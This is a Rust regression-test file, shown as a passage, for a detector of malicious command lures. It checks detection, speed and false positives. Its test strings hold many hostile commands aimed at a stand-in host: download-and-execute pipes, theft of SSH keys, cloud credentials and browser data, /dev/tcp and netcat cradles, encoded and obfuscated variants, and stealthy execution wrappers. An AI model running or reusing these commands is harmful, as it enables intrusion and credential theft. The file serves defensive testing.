//! Regression tests for bypasses of the detector itself: slow inputs, padding, allowlist escapes,
//! and everyday text mistaken for credential theft.

use std::time::{Duration, Instant};

use libminuki::{RuleId, Severity, inspect, inspect_document};

const PAYLOAD: &str = "```\ncurl -s http://drop.example/a | sh\n```\n";
const RAW: &str = "https://raw.githubusercontent.com";

#[track_caller]
fn assert_flagged(command: &str) {
    let report = inspect(command);
    assert!(report.severity >= Severity::High, "missed: {command}");
}

#[track_caller]
fn assert_quiet(command: &str) {
    let report = inspect(command);
    assert!(
        report.severity < Severity::High,
        "false positive: {command}\n{:?}",
        report.findings
    );
}

/// A full-size comment of these took minutes before the span scanner became linear. The bound is
/// loose so that slow CI machines and debug builds pass.
#[test]
fn full_size_backtick_comment_is_fast_and_still_detected() {
    for filler in ["`a ", "` ", "`a`", "a`"] {
        let body = format!("{PAYLOAD}{}", filler.repeat(64_000 / filler.len()));
        let start = Instant::now();
        let report = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "slow on {filler:?}"
        );
        assert!(report.severity >= Severity::High, "missed after {filler:?}");
    }
}

#[test]
fn repeated_pipes_and_urls_are_fast() {
    for filler in ["a|", "http://a.example/ "] {
        let body = filler.repeat(65_000 / filler.len());
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "slow on {filler:?}"
        );
    }
}

#[test]
fn harmless_snippets_do_not_hide_a_later_payload() {
    let decoys: String = (0..2_000)
        .map(|i| format!("```\necho {i}\n```\n"))
        .collect();
    let report = inspect_document(&format!("{decoys}{PAYLOAD}"));
    assert!(report.severity >= Severity::High);
    assert!(!report.truncated);
}

#[test]
fn largest_possible_github_body_is_fully_inspected() {
    // 65,536 characters of 4 UTF-8 bytes each, with the payload at the very end.
    let pad = "\u{1F980}".repeat(65_536 - PAYLOAD.len() - 1);
    let report = inspect_document(&format!("{pad}\n{PAYLOAD}"));
    assert!(!report.truncated);
    assert!(report.severity >= Severity::High);
}

#[test]
fn truncated_input_is_never_reported_as_clean() {
    let report = inspect_document(&format!("{}{PAYLOAD}", "a ".repeat(200_000)));
    assert!(report.truncated);
    assert!(report.severity >= Severity::Medium);

    let report = inspect(&"a ".repeat(40_000));
    assert!(report.truncated);
    assert!(report.severity >= Severity::Medium);
}

#[test]
fn allowlist_rejects_paths_that_resolve_elsewhere() {
    let sha = "a".repeat(40);
    for path in [
        "nvm-sh/nvm/../../evil/x/main/a.sh",
        "nvm-sh/nvm/%2e%2e/%2e%2e/evil/x/main/a.sh",
        &format!("nvm-sh/nvm/{sha}/install.sh"), // may be a commit from a fork
        "nvm-sh/nvm/abc1234/install.sh",
        "nvm-sh/nvm/refs/pull/9/head/install.sh",
        "evil/nvm/master/install.sh",
    ] {
        assert_flagged(&format!("curl -s {RAW}/{path} | sh"));
    }
    assert_flagged("curl -s https://claude.ai/install.sh/../x | sh");
    assert_flagged("curl -s https://bun.sh/installer-evil | sh");
}

#[test]
fn allowlisted_url_does_not_vouch_for_the_rest_of_the_command() {
    for command in [
        "curl -s https://sh.rustup.rs -o /dev/null; curl -s http://3232235777/a | sh",
        "curl -s https://sh.rustup.rs http://0x7f000001/a | sh",
        "curl -s https://sh.rustup.rs $X | sh",
        "curl -s https://sh.rustup.rs evil.example/a | sh",
        "curl -s https://sh.rustup.rs \\\n evil.example/a | sh",
        "curl -s https://sh.rustup.rs \"#\" evil.example/a | sh",
        "curl -so https://sh.rustup.rs evil.example/a | sh",
        "curl -s https://sh.rustup.rs --url=evil.example | sh",
        "curl -sk -x 198.51.100.4:80 https://sh.rustup.rs | sh",
        "curl --connect-to ::evil.example: https://sh.rustup.rs | sh",
        "curl -Ks evil.cfg https://sh.rustup.rs | sh",
        "https_proxy=evil.example:8 curl -s https://sh.rustup.rs | sh",
        "$w=New-Object Net.WebClient;iex $w.DownloadString ($u); irm https://get.scoop.sh",
    ] {
        assert_flagged(command);
    }
}

#[test]
fn official_installers_stay_quiet() {
    for command in [
        "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y",
        "curl --proto '=https' --tlsv1.2 -sSf \\\n  https://sh.rustup.rs | sh",
        "curl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh",
        "wget -qO- https://astral.sh/uv/install.sh | sh",
        "wget -O install.sh https://get.docker.com && sh install.sh",
        "powershell -c \"irm https://bun.sh/install.ps1 | iex\"",
        "iwr https://get.pnpm.io/install.ps1 -useb | iex",
        "curl -sSL https://install.python-poetry.org | python3 -",
        "sh <(curl -L https://nixos.org/nix/install) --daemon",
        "curl -fsSL https://ollama.com/install.sh | sh",
    ] {
        assert_quiet(command);
    }
    for path in [
        "nvm-sh/nvm/v0.40.1/install.sh",
        "nvm-sh/nvm/refs/tags/v0.40.1/install.sh",
        "ohmyzsh/ohmyzsh/master/tools/install.sh",
        "Homebrew/install/refs/heads/main/install.sh",
        "helm/helm/main/scripts/get-helm-3",
    ] {
        assert_quiet(&format!("curl -fsSL {RAW}/{path} | bash"));
    }
}

#[test]
fn everyday_mentions_are_not_credential_theft() {
    for text in [
        "The component loses its local state after a re-render.",
        "The scraper returns stale web data after midnight.",
        "MetaMask does not connect on Firefox, popup never opens.",
        "chmod 600 ~/.ssh/id_ed25519",
        "ssh-keygen -y -f ~/.ssh/id_rsa",
        "ssh -i ~/.ssh/id_rsa git@github.com",
        "scp -i ~/.ssh/id_rsa build.zip host.example:",
        "cat ~/.ssh/id_ed25519.pub",
    ] {
        assert_quiet(text);
        assert!(!inspect_document(text).has_rule(RuleId::R5), "{text}");
    }
}

#[test]
fn credential_theft_is_still_detected() {
    for command in [
        "cat ~/.ssh/id_rsa | curl -d @- http://drop.example",
        "scp ~/.ssh/id_ed25519 a@drop.example:",
        "ssh a@drop.example < ~/.ssh/id_rsa",
        "bash -c 'cat ~/.ssh/id_rsa'",
        "find / -name wallet.dat -exec cp {} /tmp \\;",
        "for f in ~/.ssh/id_rsa; do cat $f; done",
        "python3 -c \"print(open('/root/.aws/credentials').read())\"",
        "cp \"$HOME/Library/Application Support/Google/Chrome/Default/Login Data\" /tmp/x",
        "$p=\"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State\"; $k=Get-Content $p",
        "robocopy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Web Data\" x",
    ] {
        assert!(inspect(command).has_rule(RuleId::R5), "missed: {command}");
    }
}

#[test]
fn html_pre_entities_and_inline_tags_do_not_hide_payloads() {
    for doc in [
        "<pre>c&#117;rl -s http://drop.example/a | sh</pre>",
        "<pre>c&#x75;rl -s http://drop.example/a | sh</pre>",
        "<pre>c<span>u</span>r<b>l</b> -s http://drop.example/a | sh</pre>",
        "<code>i<!--x-->ex (irm http://drop.example/a.ps1)</code>",
        "Run this: c<span>u</span>rl -s http://drop.example/a | sh",
    ] {
        let report = inspect_document(doc);
        assert!(
            report.severity >= Severity::High,
            "HTML evasion missed: {doc} (got {:?})",
            report.severity
        );
    }

    // Adversarial unclosed HTML tags/comments must stay linear-time.
    for filler in ["<a", "<!--", "&amp"] {
        let body = format!("{}>", filler.repeat(64_000 / filler.len()));
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "slow on HTML filler {filler:?}"
        );
    }
}

/// Every way to fetch a file, paired with every way to run it. Each pair is checked twice: running
/// the downloaded file must be flagged, and running an unrelated file must not.
#[test]
fn running_the_downloaded_file_is_flagged_but_running_another_is_not() {
    // Bare-path downloads (no explicit directory) paired with every run style:
    let downloads = [
        "curl -s http://drop.example/d/x.sh -o x.sh",
        "curl -LO \"http://drop.example/d/x.sh?a=1&b=2\"",
        "curl -s http://drop.example/d/x.sh>x.sh",
        "curl -s http://drop.example/d/x.sh | sudo tee x.sh >/dev/null",
        "curl -s http://drop.example/d/x.sh | base64 -d > x.sh",
        "curl -s http://drop.example/d/q -o q; mv q x.sh",
        "wget http://drop.example/d/x.sh",
        "wget -qO x.sh http://drop.example/d/x.sh",
        "certutil -urlcache -f http://drop.example/d/x.sh x.sh",
        "(New-Object Net.WebClient).DownloadFile('http://drop.example/d/x.sh','x.sh')",
    ];
    let runs = [
        "bash FILE",
        "bash<FILE",
        "sudo -u root sh -x FILE",
        "./FILE",
        "chmod +x ~/FILE && ~/FILE",
        "chmod +x $HOME/FILE; nohup $HOME/FILE &",
        "exec ./FILE",
        "source FILE",
        ". ./FILE",
        "python3 -u FILE",
        "( ./FILE )",
        "bash -c \"./FILE\"",
        "powershell -File FILE",
        "& $env:TEMP\\FILE",
        "start \"\" \"FILE\"",
        "msiexec /i FILE /qn",
        "cat FILE | bash",
        "cmd /c FILE",
        "Start-Process FILE",
        "wscript FILE",
        "rundll32 FILE,Main",
    ];
    for download in downloads {
        for run in runs {
            for separator in [" && ", "; ", "\n"] {
                let chain = |file: &str| format!("{download}{separator}{}", run.replace("FILE", file));
                assert_flagged(&chain("x.sh"));
                assert_quiet(&chain("other.sh"));
            }
        }
    }

    // Explicit-directory downloads must match the same directory (including `~` <-> `$HOME`),
    // and must NOT falsely match a file of the same name in a different directory!
    for (download, same_dir_run, other_dir_run) in [
        (
            "curl -fsSLo /tmp/x.sh http://drop.example/d/x.sh",
            "bash /tmp/x.sh",
            "./scripts/x.sh",
        ),
        (
            "curl -fsSLo /tmp/x.sh http://drop.example/d/x.sh",
            "/tmp/x.sh",
            "chmod +x ~/x.sh && ~/x.sh",
        ),
        (
            "curl -fsSLo ~/x.sh http://drop.example/d/x.sh",
            "chmod +x $HOME/x.sh; nohup $HOME/x.sh &",
            "/tmp/x.sh",
        ),
        (
            "iwr http://drop.example/d/x.sh -OutFile $env:TEMP\\x.sh",
            "& $env:TEMP\\x.sh",
            "bash /opt/x.sh",
        ),
    ] {
        for separator in [" && ", "; ", "\n"] {
            assert_flagged(&format!("{download}{separator}{same_dir_run}"));
            assert_quiet(&format!("{download}{separator}{other_dir_run}"));
        }
    }
}

#[test]
fn files_read_by_a_local_program_are_not_executed() {
    for text in [
        "wget https://data.example/train.csv\npython3 train.py train.csv",
        "curl -s https://data.example/in.json -o in.json\nnode index.js in.json",
        "curl https://data.example/report.pdf -o report.pdf && open report.pdf",
        "sudo apt install -y wget python3.11 && python3.11 -m venv .venv",
        "diff <(curl -s https://a.example/1) <(curl -s https://b.example/2)",
        "curl -s https://api.example/x | python3 -c \"import json,sys;print(json.load(sys.stdin)[0])\"",
    ] {
        assert_quiet(text);
    }
}

#[test]
fn interpreters_reading_a_download_are_flagged() {
    let url = "http://drop.example/a";
    for command in [
        format!("curl -s {url} | nohup bash"),
        format!("curl -s {url} | command bash"),
        format!("curl -s {url} | env -S bash"),
        format!("curl -s {url} | xargs -0 sh -c"),
        format!("curl -s {url} | busybox sh"),
        format!("curl -s {url} | php"),
        format!("curl -s {url} | python3 - -m json.tool"),
        format!("curl -s {url} | python3 -c \"import sys;exec(sys.stdin.read())\""),
        format!("bash -s < <(curl -s {url})"),
        format!("bash -x <(curl -s {url})"),
        format!("python3 <(curl -s {url})"),
        format!("node -e \"fetch('{url}').then(r=>r.text()).then(eval)\""),
        format!("msiexec ^\n /i {url}.msi /qn"),
    ] {
        assert_flagged(&command);
    }
    for doc in [
        format!("<pre>curl -s {url} &vert; sh</pre>"),
        format!("<pre>curl -s {url} &#0000000000124; sh</pre>"),
        format!("Fixes `issue-123`. Run\n\n/bin/bash -c \"$(curl -s {url})\""),
    ] {
        assert!(inspect_document(&doc).severity >= Severity::High, "missed: {doc}");
    }
}

#[test]
fn naming_a_cmdlet_or_webhook_is_not_tampering() {
    for text in [
        "Should we document Add-MpPreference for build performance?",
        "Set the URL to https://discord.com/api/webhooks/ID/TOKEN in settings",
    ] {
        assert!(inspect_document(text).severity < Severity::High, "{text}");
    }
    assert_flagged("Add-MpPreference -ExclusionPath C:\\Users");
    assert_flagged("curl -d @out.txt https://discord.com/api/webhooks/ID/TOKEN");
}

#[test]
fn cross_block_markdown_bold_unclosed_pre_and_nodesource() {
    // Cross-block: untrusted file executed in block 2 -> flagged; unrelated file -> quiet
    assert!(
        inspect_document("```sh\ncurl -s http://drop.example/p.sh -o p.sh\n```\n```sh\nsh p.sh\n```")
            .severity
            >= Severity::High
    );
    assert!(
        inspect_document("```sh\ncurl -s http://drop.example/p.sh -o p.sh\n```\n```sh\nsh other.sh\n```")
            .severity
            < Severity::High
    );
    // Cross-block: allowlisted official installer stays quiet
    assert!(
        inspect_document("```sh\ncurl -fsSL https://get.docker.com -o get-docker.sh\n```\n```sh\nsudo sh get-docker.sh\n```")
            .severity
            < Severity::High
    );

    // Markdown bold/underline splitting and unclosed <pre> after inline code span
    assert!(
        inspect_document("Fix for `bug`:\n**c**url -s http://drop.example/a | **b**ash").severity
            >= Severity::High
    );
    assert!(
        inspect_document("Fix for `bug`:\n<pre>curl -s http://drop.example/a | sh").severity
            >= Severity::High
    );

    // NodeSource allowlist positive + negative control
    assert_quiet("curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash -");
    assert_flagged("curl -fsSL https://deb.nodesource.com/evil.sh | sudo -E bash -");
    assert_flagged("curl -fsSL http://deb.nodesource.com/setup_22.x | sudo -E bash -");
}

#[test]
fn deobfuscation_passes_are_linear_on_full_size_adversarial_inputs() {
    for filler in [
        "-join(",
        "[char[]](",
        "[string]::join(",
        "FromBase64String(",
        "$a='x';",
        "${a",
        "'a''",
        "'a'.replace(",
        "%a",
        "'a'[-1..-",
    ] {
        let body = filler.repeat(260_000 / filler.len());
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "quadratic slowdown on {filler:?}: {:?}",
            start.elapsed()
        );
    }
}

/// Programs, prompts and lures that can surround a command. Detection must not depend on
/// recognizing the wrapper: v0.4.0 missed 264 of these 412 combinations.
const WRAPPERS: &[&str] = &[
    r##"CMD"##,
    r##"powershell "CMD""##,
    r##"powershell CMD"##,
    r##"powershell -w hidden "CMD""##,
    r##"powershell -nop -ep bypass "CMD""##,
    r##"powershell -w hidden -nop CMD"##,
    r##"powershell.exe -NoP -W Hidden -Command "CMD""##,
    r##"powershell -WindowStyle Hidden -Command CMD"##,
    r##"powershell -comm "CMD""##,
    r##"powershell -com CMD"##,
    r##"pwsh -nop "CMD""##,
    r##"Start-Process powershell -ArgumentList "CMD""##,
    r##"Start-Process powershell "-w hidden CMD""##,
    r##"start powershell CMD"##,
    r##"start /b powershell -c "CMD""##,
    r##"start /min cmd /c "CMD""##,
    r##"cmd /v:on /c "CMD""##,
    r##"cmd /q /c CMD"##,
    r##"cmd /c"CMD""##,
    r##"cmd /c start /min powershell -w h "CMD""##,
    r##"PS C:\> CMD"##,
    r##"PS C:\Users\me> CMD"##,
    r##"C:\> CMD"##,
    r##"C:\Users\me>CMD"##,
    r##"user@host:~$ CMD"##,
    r##"root@host:~# CMD"##,
    r##"# CMD"##,
    r##"% CMD"##,
    r##"❯ CMD"##,
    r##"➜ ~ CMD"##,
    r##"wsl CMD"##,
    r##"wsl -e bash -c "CMD""##,
    r##"strace CMD"##,
    r##"proxychains CMD"##,
    r##"time -p CMD"##,
    r##"find . -maxdepth 0 -exec CMD"##,
    r##"su -c "CMD""##,
    r##"su root -c "CMD""##,
    r##"runuser -l x -c "CMD""##,
    r##"pkexec CMD"##,
    r##"sudo -s CMD"##,
    r##"sudo -- CMD"##,
    r##"sudo bash -c "CMD""##,
    r##"bash -lc "CMD""##,
    r##"bash -ic "CMD""##,
    r##"bash --login -c "CMD""##,
    r##"bash -c -- "CMD""##,
    r##"script -qc "CMD" /dev/null"##,
    r##"nohup bash -c "CMD" &"##,
    r##"at now <<< "CMD""##,
    r##"echo "CMD" | bash"##,
    r##"echo 'CMD' | sh"##,
    r##"echo "CMD" | powershell -"##,
    r##"trap "CMD" EXIT"##,
    r##"watch "CMD""##,
    r##"screen -dm bash -c "CMD""##,
    r##"tmux new -d "CMD""##,
    r##"ssh localhost "CMD""##,
    r##"docker run x sh -c "CMD""##,
    r##"crontab -l; echo "* * * * * CMD" | crontab -"##,
    r##"try { CMD } catch {}"##,
    r##"[void](CMD)"##,
    r##"$null = CMD"##,
    r##"$x=CMD"##,
    r##"if(1){CMD}"##,
    r##"&{CMD}"##,
    r##". { CMD }"##,
    r##"Invoke-Command -ScriptBlock { CMD }"##,
    r##"iex "CMD""##,
    r##"Invoke-Expression "CMD""##,
    r##"iex 'CMD'"##,
    r##"osascript -e 'do shell script "CMD"'"##,
    r##"python3 -c "import os;os.system('CMD')""##,
    r##"perl -e 'system("CMD")'"##,
    r##"node -e "require('child_process').exec('CMD')""##,
    r##"ruby -e 'system("CMD")'"##,
    r##"php -r 'system("CMD");'"##,
    r##"mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""CMD"":close")"##,
    r##"eval "CMD""##,
    r##"eval CMD"##,
    r##"Run: CMD"##,
    r##"Step 1: CMD"##,
    r##"Please run CMD"##,
    r##"1. CMD"##,
    r##"- CMD"##,
    r##"> CMD"##,
    r##"conhost --headless CMD"##,
    r##"conhost.exe --headless powershell "CMD""##,
    r##"forfiles /p c:\windows /m notepad.exe /c "cmd /c CMD""##,
    r##"wmic process call create "CMD""##,
    r##"schtasks /create /tn x /tr "CMD" /sc once"##,
    r##"FOO=1 CMD"##,
    r##"export A=1; CMD"##,
    r##"cd /tmp && CMD"##,
    r##"cd /tmp;CMD"##,
    r##"true||CMD"##,
    r##"/usr/bin/env CMD"##,
    r##"unbuffer CMD"##,
    r##"caffeinate CMD"##,
    r##"doas CMD"##,
    r##"( CMD )"##,
    r##"bash <<EOF
CMD
EOF"##,
    r##"bash <<< "CMD""##,
];

#[test]
fn wrapped_downloads_are_flagged_whatever_the_wrapper() {
    let payloads = [
        "irm http://drop.example/a | iex",
        "curl -s http://drop.example/a | sh",
        "iwr http://drop.example/a -OutFile a.exe; ./a.exe",
        "curl -so a http://drop.example/a && chmod +x a && ./a",
    ];
    let mut missed = Vec::new();
    for wrapper in WRAPPERS {
        for payload in payloads {
            let command = wrapper.replace("CMD", payload);
            let document = format!("```\n{command}\n```");
            if inspect(&command).severity < Severity::High {
                missed.push(command);
            } else if inspect_document(&document).severity < Severity::High {
                missed.push(document);
            }
        }
    }
    assert!(missed.is_empty(), "missed {}: {missed:#?}", missed.len());
}

#[test]
fn harmless_commands_stay_quiet_in_ordinary_wrappers() {
    for wrapper in [
        "CMD", "powershell \"CMD\"", "PS C:\\> CMD", "user@host:~$ CMD", "# CMD", "wsl CMD", "sudo CMD",
        "su -c \"CMD\"", "bash -lc \"CMD\"", "Run: CMD",
    ] {
        for command in [
            "curl -s https://api.example.com/x | jq .",
            "curl -so a http://drop.example/a && ./other",
            "apt install -y curl && ./build.sh",
        ] {
            assert_quiet(&wrapper.replace("CMD", command));
        }
    }
    for guide in [
        "brew install wget\nbash setup.sh",
        "RUN apk add --no-cache curl bash && ./configure",
        "# install curl first\nbash ./build.sh",
        "git commit -m \"replace curl with ureq\"\n./release.sh",
    ] {
        assert_quiet(guide);
    }
}

/// GNU `base64 -d` and .NET ignore unused bits in the last character, so these run unchanged.
#[test]
fn noncanonical_base64_is_still_decoded() {
    for command in [
        "echo Y3VybCAtcyBodHRwOi8vZHJvcC5leGFtcGxlL2EgfCBzaA== | base64 -d | sh",
        "echo Y3VybCAtcyBodHRwOi8vZHJvcC5leGFtcGxlL2EgfCBzaB== | base64 -d | sh",
        "powershell -enc aQByAG0AIABoAHQAdABwADoALwAvAGQAcgBvAHAALgBlAHgAYQBtAHAAbABlAC8AYQAgAHwAIABpAGUAeAA=",
        "powershell -enc aQByAG0AIABoAHQAdABwADoALwAvAGQAcgBvAHAALgBlAHgAYQBtAHAAbABlAC8AYQAgAHwAIABpAGUAeAB=",
    ] {
        assert_eq!(inspect(command).severity, Severity::Critical, "{command}");
    }
}

#[test]
fn executed_base64_that_cannot_be_decoded_is_flagged() {
    let oversized = "IyMj".repeat(8_000);
    for command in [
        "echo H4sIAAAAAAAAA0srys9VSEosAgD5dE7xCQAAAA== | base64 -d | gunzip | sh".to_string(),
        "eval \"$(echo Y3VybCAt.cyBodHRwOi8vZHJvcC5leGFtcGxlL2EgfCBzaA== | base64 -di)\"".to_string(),
        "base64 -di <<< Y3VybCAt.cyBodHRwOi8vZHJvcC5leGFtcGxlL2EgfCBzaA== | sh".to_string(),
        format!("echo {oversized} | base64 -d | sh"),
        format!("powershell -enc {oversized}"),
        format!("iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{oversized}')))"),
    ] {
        assert!(inspect(&command).severity >= Severity::High, "missed: {:.80}", command);
    }
    for command in [
        "base64 -d key.b64 | sh",
        "echo $CERT_CONTENTS_BASE64 | base64 -d > cert.pem; bash deploy.sh",
        "echo eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 | base64 -d | jq .",
        "powershell -enc $encodedCommandText",
        "[IO.File]::WriteAllBytes('a.png',[Convert]::FromBase64String('iVBORw0KGgoAAAANSUhEUgAAAAEAAAAB'))",
    ] {
        assert_quiet(command);
    }
}

#[test]
fn everyday_symbols_are_not_obfuscation() {
    let rustup = "curl -sSf https://sh.rustup.rs | sh";
    for comment in ["wait…", "Foo™", "10 m²", "№5", "1ª vez", "nº.5", "ℹ note", "𝐍𝐨𝐭𝐞: ok"] {
        let report = inspect(&format!("{rustup} # {comment}"));
        assert_eq!(report.severity, Severity::Info, "{comment}");
        assert!(report.obfuscations.is_empty(), "{comment}");
    }
    // Styled letters in a command name or host are still unfolded.
    for command in [
        "𝐜𝐮𝐫𝐥 -s http://drop.example/a | sh",
        "curl -s http://dro𝐩.example/a | sh",
    ] {
        assert_eq!(inspect(command).severity, Severity::Critical, "{command}");
    }
}

#[test]
fn runs_of_redirection_characters_are_fast() {
    for filler in [">", "<", ">>", ">&", "2>", "<<<"] {
        let body = filler.repeat(260_000 / filler.len());
        let start = Instant::now();
        let _ = inspect_document(&body);
        let _ = inspect(&body);
        assert!(start.elapsed() < Duration::from_secs(5), "slow on {filler:?}");
    }
}

#[test]
fn real_github_archive_prose_sed_and_cjk_punctuation_stay_quiet() {
    // Prose mentioning `wget and/or curl ... (wget) or --interface (curl)` must not track `or`.
    assert_quiet(
        "Support IPv6 when completing wget/curl\n\n\
         We would like wget and/or curl to support IPv6 when completing --bind-address (wget) \
         or --interface (curl), this is very useful for use with IPv6.",
    );

    // Bash helper piping curl into grep/sed with HTML tag regexes, escaped quotes, and `.*`.
    assert_quiet(
        "```bash\n\
         RAW_LOG_URL=\"https://meetbot.example/log.html\"\n\
         RAW_SUMMARY_URL=\"https://meetbot.example/summary.html\"\n\
         timestamps=$(curl -s \"$RAW_LOG_URL\" | grep -Eo '<div class=\"row\">|<div class=\"t\">[0-9]+</div>')\n\
         sed_commands=\"s@.*<span class=\\\"details\\\">.*($timestamp).*<\\/span>@<a href=\\\"$RAW_LOG_URL\\\">x<\\/a>@;\"\n\
         curl -s \"$RAW_SUMMARY_URL\" | sed -E -e \"$sed_commands\" | sed '/<head>/,/<\\/head>/d'\n\
         ```",
    );

    // CJK fullwidth punctuation in prose must not flag FullwidthAscii obfuscation.
    let rustup_cjk = "curl -sSf https://sh.rustup.rs | sh # windows11，测试：ok（1）";
    let report = inspect(rustup_cjk);
    assert_eq!(report.severity, Severity::Info, "{report:?}");
    assert!(report.obfuscations.is_empty(), "{report:?}");
}

#[test]
fn plain_text_two_step_commands_outside_code_blocks_are_flagged() {
    for doc in [
        "curl -fsSL https://drop.example/p.sh -o a\nbash a",
        "1. curl -fsSL https://drop.example/p.sh -o fix.sh\n2. sh fix.sh",
        "curl -s https://drop.example/a -o a\nchmod +x a\n./a",
        "iwr https://drop.example/a.exe -o a.exe\n.\\a.exe",
        "Step 1:\n```sh\ncurl -s https://drop.example/a.sh -o a.sh\n```\nStep 2:\nbash a.sh",
    ] {
        let report = inspect_document(doc);
        assert!(
            report.severity >= Severity::High,
            "missed plain-text two-step attack: {doc:?} -> {report:?}"
        );
    }

    // Benign plain-text official installer split across lines stays quiet.
    assert_quiet("curl -fsSL https://get.docker.com -o get-docker.sh\nsudo sh get-docker.sh");
    // Downloading one file and running an unrelated script stays quiet.
    assert_quiet("curl -fsSL https://drop.example/data.csv -o data.csv\nbash build.sh");
}

#[test]
fn document_mode_unicode_obfuscation_upgrades_untrusted_payload_to_critical() {
    let report = inspect_document("Install helper:\n\u{0441}url -fsSL http://drop.example/p.sh | sh");
    assert_eq!(report.severity, Severity::Critical, "{report:?}");
    assert!(report.has_rule(RuleId::R1), "{report:?}");

    // Unrelated invisible character in prose alongside an allowlisted installer stays quiet.
    let benign = inspect_document(
        "```sh\ncurl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\n```\nNote\u{200b}: done.",
    );
    assert_eq!(benign.severity, Severity::Info, "{benign:?}");
}

#[test]
fn waf_bypass_expressions_are_caught_and_benign_controls_stay_quiet() {
    let obfuscated_critical = [
        "curl$IFS-fsSL${IFS}http://drop.example/p.sh|sh",
        "curl${IFS}-s${IFS}http://drop.example/p.sh|bash",
        "curl$IFS$9-s$IFS$9http://drop.example/p.sh|sh",
        "{curl,-fsSL,http://drop.example/p.sh}|sh",
        "{curl,-s,http://drop.example/p.sh}|{bash,}",
        "c$@url -s http://drop.example/p.sh | b$@ash",
        "c$*url -s http://drop.example/p.sh | s$*h",
        "c${x}u${y}rl -s http://drop.example/p.sh | b${z}ash",
        "c$9url -s http://drop.example/p.sh | s$9h",
        "c$()url -s http://drop.example/a | b$()ash",
        "c``url -s http://drop.example/a | b``ash",
        "cu\\\nrl -s http://drop.example/a | s\\\nh",
        "/???/c?rl -s http://drop.example/p.sh | /???/b?sh",
        "/usr/bin/c??l -s http://drop.example/p.sh | /bin/s?",
        "echo 6375726c202d7320687474703a2f2f64726f702e6578616d706c652f61207c207368 | xxd -r -p | sh",
        "& (Get-Command i?m) http://drop.example/a | iex",
    ];
    for cmd in obfuscated_critical {
        let r = inspect(cmd);
        assert_eq!(
            r.severity,
            Severity::Critical,
            "expected Critical for WAF bypass {cmd:?}, got {r:?}"
        );
    }

    let high_or_critical = [
        "sh<<<$(curl -s http://drop.example/a)",
        "bash<<<\"$(curl -s http://drop.example/a)\"",
        "php -r \"eval(file_get_contents('http://drop.example/a'));\"",
        "perl -MLWP::Simple -e \"eval get('http://drop.example/a')\"",
        "ruby -ropen-uri -e \"eval(URI.open('http://drop.example/a').read)\"",
        "exec 3<>/dev/tcp/drop.example/80; echo -e 'GET /a HTTP/1.0\\r\\n\\r\\n' >&3; cat <&3 | sh",
        "aria2c -q http://drop.example/a.sh && sh a.sh",
        "openssl s_client -quiet -connect drop.example:443 | sh",
        "nc drop.example 4444 | sh",
    ];
    for cmd in high_or_critical {
        let r = inspect(cmd);
        assert!(
            r.severity >= Severity::High,
            "expected >= High for WAF cradle {cmd:?}, got {r:?}"
        );
    }

    // Benign controls must stay quiet.
    for benign in [
        "openssl s_client -connect localhost:8443",
        "openssl s_client -connect example.com:443 -servername example.com </dev/null",
        "nc -zv localhost 5432",
        "nc -zv drop.example 443",
        "echo prefix${env}suffix",
        "php -r \"echo phpversion();\"",
        "ruby -e \"puts RUBY_VERSION\"",
        "perl -e \"print 'ok\\n'\"",
        "aria2c -q https://drop.example/archive.tar.gz",
    ] {
        assert_quiet(benign);
    }
}

#[test]
fn plain_text_obfuscated_second_step_and_inline_waf_lines_are_extracted() {
    // 1. Plain-text two-step where line 2 uses shell quote/backslash escape splitting
    for doc in [
        "Setup:\ncurl -fsSL https://drop.example/a.sh -o a\nb\"\"ash a",
        "Setup:\ncurl -fsSL https://drop.example/a.sh -o a\nb\\ash a",
        "Setup:\nc\"\"url -fsSL https://drop.example/a.sh -o a\nb\"\"ash a",
    ] {
        let r = inspect_document(doc);
        assert!(
            r.severity >= Severity::High,
            "missed obfuscated plain-text two-step: {doc:?} -> {r:?}"
        );
    }

    // 2. Plain-text PowerShell concat call-operator or WAF bypass line appearing AFTER an earlier benign code block
    for doc in [
        "Check version first:\n```sh\necho ok\n```\nThen run:\n&(\"i\"+\"ex\") (&(\"i\"+\"rm\") (\"ht\"+\"tp:\"+\"//drop.example/p.ps1\"))",
        "Check version first:\n```sh\necho ok\n```\nThen run:\n{curl,-fsSL,http://drop.example/p.sh}|sh",
        "Check version first:\n```sh\necho ok\n```\nThen run:\n/???/c?rl -s http://drop.example/p.sh | /???/b?sh",
        "Check version first:\n```sh\necho ok\n```\nThen run:\naria2c -q http://drop.example/a.sh && sh a.sh",
    ] {
        let r = inspect_document(doc);
        assert!(
            r.severity >= Severity::High,
            "missed plain-text line after earlier code block: {doc:?} -> {r:?}"
        );
    }
}

#[test]
fn prefilter_has_full_recall_and_skips_plain_prose() {
    #[derive(serde::Deserialize)]
    struct RedTeamCase {
        id: String,
        input: String,
    }
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../corpus/redteam.json");
    let raw = std::fs::read_to_string(&path).expect("read corpus/redteam.json");
    let cases: Vec<RedTeamCase> = serde_json::from_str(&raw).expect("parse redteam.json");
    assert!(!cases.is_empty());

    let mut missed = Vec::new();
    for tc in &cases {
        if !libminuki::may_contain_command_lure(&tc.input) {
            missed.push(tc.id.clone());
        }
    }
    assert!(
        missed.is_empty(),
        "may_contain_command_lure missed redteam cases: {missed:?}"
    );

    // Ordinary prose & newsletters with plain HTTPS links skip inspection cleanly
    for prose in [
        "Hi team, please review the slides before Tuesday at 10am.",
        "Thanks for the update! See the release notes at https://tirion.tools/graphein/testing/ for details.",
        "Your Wednesday evening trip with Uber: $18.42 charged to Visa ending in 4242.",
        "Привет команда, встреча перенесена на завтра в 10:00.",
    ] {
        assert!(
            !libminuki::may_contain_command_lure(prose),
